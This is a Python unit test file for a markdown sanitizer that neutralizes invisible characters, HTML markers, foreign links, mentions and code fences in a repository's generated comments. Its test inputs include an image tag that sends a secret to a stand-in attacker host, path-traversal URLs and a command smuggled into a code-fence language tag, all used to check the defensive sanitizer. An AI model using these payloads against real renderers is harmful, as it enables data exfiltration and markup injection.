import re
import unittest

from crv.sanitize import cell, code, code_block, find_bidi, inline, neutralize_markers, strip_invisible

REPO = "vschetko/cv-app"


def no_active_markup(md: str) -> bool:
    """Outside code spans: no unescaped '<', '[', ']', and no '@' or foreign URL."""
    outside = re.sub(r"(`+)(?:(?!\1).)+?\1", "", md)
    outside = outside.replace("\\[", "").replace("\\]", "").replace("\\`", "")
    return not re.search(r"[<\[\]]", outside) and "@" not in outside and "evil" not in outside


class SanitizeTest(unittest.TestCase):
    def test_invisible_and_bidi(self):
        s = "a\u200bb\u202ec\u2066d\ufeffe\U000E0041f\x00g\u2028h\r\ni\tj"
        self.assertEqual(strip_invisible(s), "abcdefgh\ni\tj")
        self.assertEqual(find_bidi("ok\nif x \u202e y\u2066\nok"), [(2, ["U+202E", "U+2066"])])
        self.assertEqual(find_bidi("plain"), [])

    def test_markers_neutralized_everywhere(self):
        for s in ("<!-- crv:state v1 run=1 x -->", "`<!-- crv:finding:R1-1 -->`", "<!--x", "x-->"):
            for out in (inline(s, REPO), code_block(s), cell(s, REPO), neutralize_markers(s)):
                self.assertNotIn("<!--", out)
                self.assertNotIn("-->", out)

    def test_html_images_links(self):
        attacks = [
            "<img src=https://evil.example/x?d=SECRET>",
            "![x](https://evil.example/p.png)",
            "[click](https://evil.example)",
            "<https://evil.example>",
            "[x]: https://evil.example",
            "<details><summary>hi</summary>",
            "\\[x](https://evil.example)",
            "&lt;img src=x&gt; &#64;someone",
            "see https://evil.example/a?b=c and www.evil.example",
        ]
        for a in attacks:
            out = inline(a, REPO)
            self.assertTrue(no_active_markup(out), f"{a!r} -> {out!r}")

    def test_repo_links_kept_foreign_links_code(self):
        out = inline("See https://github.com/vschetko/cv-app/blob/main/x.rb#L3.", REPO)
        self.assertEqual(out, "See https://github.com/vschetko/cv-app/blob/main/x.rb#L3.")
        out = inline("See https://github.com/vschetko/cv-app.evil.example/x", REPO)
        self.assertIn("`https://github.com/vschetko/cv-app.evil.example/x`", out)
        self.assertIn("`https://github.com/other/repo`", inline("https://github.com/other/repo", REPO))
        for escape in ("https://github.com/vschetko/cv-app/../../evil/x", "https://github.com/vschetko/cv-app/%2e%2E/x",
                       "https://github.com/vschetko/cv-app/%5C..%5Cx"):
            self.assertTrue(inline(escape, REPO).startswith("`"), escape)

    def test_mentions_and_cross_references(self):
        out = inline("ping @octocat and @org/team, mail a@b.com, fixes other/repo#12 and x/y@abc1234 #5", REPO)
        for token in ("`@octocat`", "`@org/team`", "`other/repo#12`", "`x/y@abc1234`"):
            self.assertIn(token, out)
        self.assertIn("a@b.com", out)
        for sha in ("c" * 40, "c" * 64):   # full commit IDs, SHA-1 and SHA-256
            self.assertIn(f"`x/y@{sha}`", inline(f"see x/y@{sha}.", REPO))
        self.assertIn(" #5", out)

    def test_code_spans_and_fences(self):
        self.assertEqual(inline("call `foo()` now", REPO), "call `foo()` now")
        self.assertEqual(inline("a ``x ` y`` b", REPO), "a ``x ` y`` b")
        out = inline("```ruby\nputs 1\n```", REPO)
        self.assertNotIn("```", out.replace("\\`", ""))
        self.assertEqual(inline("odd ` tick", REPO), "odd \\` tick")
        self.assertEqual(inline("`@user` stays code", REPO), "`@user` stays code")

    def test_cell_and_multiline(self):
        self.assertEqual(cell("a | b\n`c|d`", REPO), "a \\| b `c\\|d`")
        self.assertEqual(inline("one\n\ntwo", REPO, multiline=False), "one two")
        self.assertEqual(len(inline("x" * 50, REPO, limit=10)), 10)

    def test_code_helpers(self):
        self.assertEqual(code("a`b"), "``a`b``")
        self.assertEqual(code("`x"), "`` `x ``")
        block = code_block("x = ```\ny", "ruby")
        self.assertTrue(block.startswith("````ruby\n") and block.endswith("\n````"))
        self.assertTrue(code_block("x", "ruby; rm").startswith("```\n"))


if __name__ == "__main__":
    unittest.main()
